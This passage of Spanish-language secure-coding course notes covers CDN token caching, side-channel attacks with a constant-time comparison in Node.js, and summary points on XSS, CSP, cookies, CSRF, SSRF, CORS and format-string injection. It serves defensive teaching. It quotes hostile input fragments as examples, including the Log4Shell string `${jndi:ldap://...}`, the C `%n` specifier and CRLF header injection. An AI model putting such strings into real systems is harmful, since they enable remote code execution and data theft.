| **Cacheo en la CDN** | Un atacante podía crear un **enlace especial** que hacía que la **CDN cacheara el token de acceso** de la víctima | **Robo de cuenta**: ver el historial de chats y los datos de facturación de otro usuario |

> Con Redis como caché (algo muy habitual con Node + BullMQ), usa **claves que incluyan el usuario** (`perfil:${userId}`), nunca solo la ruta, y configura la CDN para **no cachear** respuestas con `Authorization` o cookies de sesión.

## Ataques de canal lateral (*side-channel*)

A veces tu software envía **salida relevante para la seguridad que no tenías intención de enviar**.

Un **ataque de canal lateral** obtiene información no autorizada **aprovechando cómo está implementado el software**, en lugar de romper un algoritmo o encontrar un defecto.

| Tipo | Cómo funciona | Ejemplo |
| --- | --- | --- |
| **De tiempo** (*timing*) | Medir **cuánto tardan** distintos cálculos. Incluso **por red**: la estadística moderna compensa buena parte del ruido (*jitter*) | Comparar un token carácter a carácter (`===`) tarda más cuantos más caracteres aciertas → se adivina poco a poco. O el login que responde más rápido si el usuario no existe |
| **De caché** | Vigilar los **accesos a la caché**, normalmente en un entorno físico **compartido** (como un servicio en la nube) | Spectre, Meltdown, Flush+Reload entre máquinas virtuales del mismo servidor |
| **De consumo eléctrico** | Observar las **variaciones del consumo eléctrico** | Extraer la clave de una tarjeta inteligente midiendo su consumo |
| **Remanencia de datos** | **Leer datos** después de que se creía que estaban **borrados** | Recuperar archivos de un disco "formateado" o de un volumen de nube reasignado |

> Los **sistemas criptográficos** son blancos frecuentes, así que las librerías criptográficas deben estar **diseñadas especialmente** para resistirlos (se verá en Criptografía, parte 3).

```js
const crypto = require('node:crypto');
// ❌ Se detiene en el primer carácter distinto → filtra información por el tiempo
if (tokenRecibido === tokenEsperado) { /* ... */ }
// ✅ Tiempo constante (los dos buffers deben tener la misma longitud)
const a = Buffer.from(tokenRecibido), b = Buffer.from(tokenEsperado);
if (a.length === b.length && crypto.timingSafeEqual(a, b)) { /* ... */ }
```

### Contramedidas y orientación práctica

Fuera de la criptografía, contrarrestarlos **puede ser difícil**. En entornos de **alto riesgo**, lo mejor suele ser **eliminar o limitar los recursos compartidos**:

- usar **hardware de un solo propósito**;
- pagar **instancias de nube de un solo inquilino** (*single-tenant*, p. ej. Azure Dedicated Host);
- impedir que el atacante **observe el consumo eléctrico**.

Por suerte, salvo contra sistemas criptográficos, los ataques de canal lateral son **menos comunes hoy**. La mayoría de desarrolladores debe centrarse **primero en el resto de problemas del curso**, y solo después, en circunstancias **especializadas**, preocuparse por los canales laterales.

> Los atacantes no se molestan en montar un ataque de canal lateral si el software está **lleno de vulnerabilidades más fáciles** como XSS o desbordamientos de búfer.

## Ideas clave

- La salida también es un punto de ataque: lo que envías al navegador u otro sistema puede convertirse en código (XSS).
- Muestra lo mínimo al usuario no confiable: sin versión antes del login, sin decir por qué falló el login, contraseñas ocultas, sin comentarios en el código enviado.
- Protégete de clientes lentos (timeouts, libera locks antes de responder), respeta que GET/HEAD no cambian nada, y declara siempre el tipo MIME y el charset (UTF-8).
- XSS (CWE-79, #2 del Top 25): datos del atacante mezclados sin escapar en la salida que el navegador ejecuta. Se ataca al navegador, pero la culpa es de quien genera la página. Tres tipos: persistente (BD), reflejado (URL → respuesta) y basado en DOM (el propio JS del cliente).
- Contra el XSS: escapa la salida no confiable (`& < > " '` → entidades HTML), con el escape adecuado a cada contexto (HTML, URL, JS, cabeceras). Como hay que acertar siempre, usa frameworks con auto-escaping (React, EJS `<%= %>`, Jinja, ERB) y evita sus salidas sin escapar (`dangerouslySetInnerHTML`, `<%- %>`, `innerHTML`).
- Si tienes que permitir algo de HTML del usuario, usa una lista blanca exacta de etiquetas y atributos con una librería probada (sanitize-html, DOMPurify); hacerlo a mano es muy fácil de hacer mal.
- Las URLs incrustadas tienen su propio escape: UTF-8 y luego `%hh` para todo byte que no sea `A-Z a-z 0-9 . - * _` (espacio = `%20` o `+`). En JS, `encodeURIComponent`/`URLSearchParams`; y lista blanca de schemes (`http`/`https`) si el usuario controla la URL entera.
- Sin framework con auto-escaping: wrapper que escape Y escriba en un solo paso. Filtrar la entrada con dureza ayuda pero no basta (O'Malley). `HttpOnly` es un endurecimiento leve. Ninguna medida sola basta: combina auto-escaping con CSP.
- CSP: defensa en profundidad que limita el daño de un XSS. Envíala como cabecera HTTP (mejor que `<meta>`). `default-src 'self'` solo permite recursos del propio sitio y bloquea scripts/estilos en línea y `eval`, así que saca todo el JS y CSS a archivos aparte. Usa la CSP más restrictiva posible y relájala solo donde haga falta.
- Mínimo privilegio en la CSP: estricta en casi todas las páginas; si hace falta, permite sitios concretos (cuidado con la privacidad) o hashes de scripts en línea (mejor moverlos a archivos). `frame-ancestors 'none'` (o `'self'`) evita el clickjacking.
- Otras cabeceras: `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY/SAMEORIGIN` (obsoleta frente a `frame-ancestors`, útil para IE) y HSTS `max-age=31536000`. Nunca metas datos del usuario sin validar en cabeceras: un `\r\n` permite inyectar cabeceras (header splitting).
- Cookies: datos que el servidor envía al navegador y que este devuelve en cada petición a ese servidor (con restricciones); suelen identificar la sesión.
- Atributos de cookies: `Secure` (solo HTTPS), `HttpOnly` (invisible para JS) y `SameSite` al menos `Lax` (`Strict` si se puede); sin expiración = cookie de sesión.
- Cookies de rastreo: con `SameSite=None` y expiración larga permiten seguir al usuario entre sitios (imágenes de terceros); son un problema de privacidad regulado por leyes de consentimiento. Las cookies de sesión, en cambio, ayudan a la seguridad.
- HTTP no tiene estado; las cookies permiten implementar sesiones de login (el periodo entre iniciar y cerrar sesión).
- Sesiones seguras: session id de ≥128 bits de un CSPRNG (no `Math.random()`), por HTTPS con `Secure` y `HttpOnly`; id nuevo en cada login (contra session fixation, CWE-384); logout que invalide en el servidor y borre la cookie; expiración por inactividad.
- CSRF: otra web hace que el navegador del usuario envíe una petición a tu sitio con su sesión, y el servidor la cree intencionada. Es lo contrario del XSS: XSS engaña al cliente, CSRF engaña al servidor.
- Redirección abierta (CWE-601): redirigir a una URL que da el usuario facilita el phishing. Evítalo; si no, mapea ids a destinos propios, permite solo rutas locales (sin `//` ni `\`) o usa una lista blanca de hosts. Cuidado también con los forwards internos.
- Tabnapping: un `target` con nombre propio (o `window.open` con nombre) hacia un sitio no confiable le da `window.opener`, y puede redirigir tu pestaña a una copia falsa. Usa `rel="noopener"`. `_blank`, `_self`, `_parent` y `_top` ya están protegidos; `noreferrer` solo hace falta si relajas la política de referrer.
- SSRF (CWE-918, A10 OWASP 2021): si el servidor pide una URL que controla el usuario, este puede usar otro esquema (`file:`, `gopher:`), otro host (localhost, metadatos de la nube), puertos y codificaciones raras. Construye URLs con lo mínimo: solo `https:`, sin puerto ni usuario, lista blanca de hosts (o mapear ids), sin seguir redirecciones.
- Política del mismo origen: el JS solo puede leer recursos de su mismo origen (protocolo + puerto + host). CORS permite relajarla declarando en cabeceras qué orígenes y métodos se aceptan; bien configurado es útil, demasiado permisivo expone datos.
- CORS: peticiones simples (GET/HEAD/POST con cabeceras y Content-Type básicos) vs. con preflight `OPTIONS`. Evita `Access-Control-Allow-Credentials: true`; si lo usas, lista blanca exacta de orígenes (nunca reflejar cualquier `Origin`). `*` solo para datos públicos que no varían, y `Vary: Origin` cuando la respuesta depende del origen.
- Nunca dejes que el usuario controle la cadena de formato o la plantilla: en C (`printf(entrada)`, `%n`) permite leer y escribir memoria; en plantillas, ejecutar código (SSTI); en log4j (Log4Shell, `${jndi:ldap://...}`), RCE. El usuario aporta datos, no formatos. Locale para elegir entre plantillas confiables, ok.
- Minimiza el feedback: sin versión antes del login, contraseñas ocultas (ojo opcional), "usuario o contraseña incorrectos", no revelar si un email o cuenta existe (registro, reset), detalles al log de auditoría y permisos claros (CWE-200).
- Datos sensibles: no los caches (servidor, navegador, proxies, CDN). `Cache-Control: no-store, must-revalidate` (estándar; `no-cache` no basta). El 70 % de sitios sensibles fallaba en 2017 por usar métodos no estándar; ChatGPT 2023 filtró datos por un bug de Redis y robó cuentas por cacheo en la CDN.
- Canales laterales (tiempo, caché, consumo, remanencia): filtran información por cómo se implementa el software. Importan sobre todo en criptografía (usa librerías que los resisten, `timingSafeEqual` para comparar secretos); en alto riesgo, no compartir recursos. Pero primero arregla lo básico (XSS, desbordamientos).
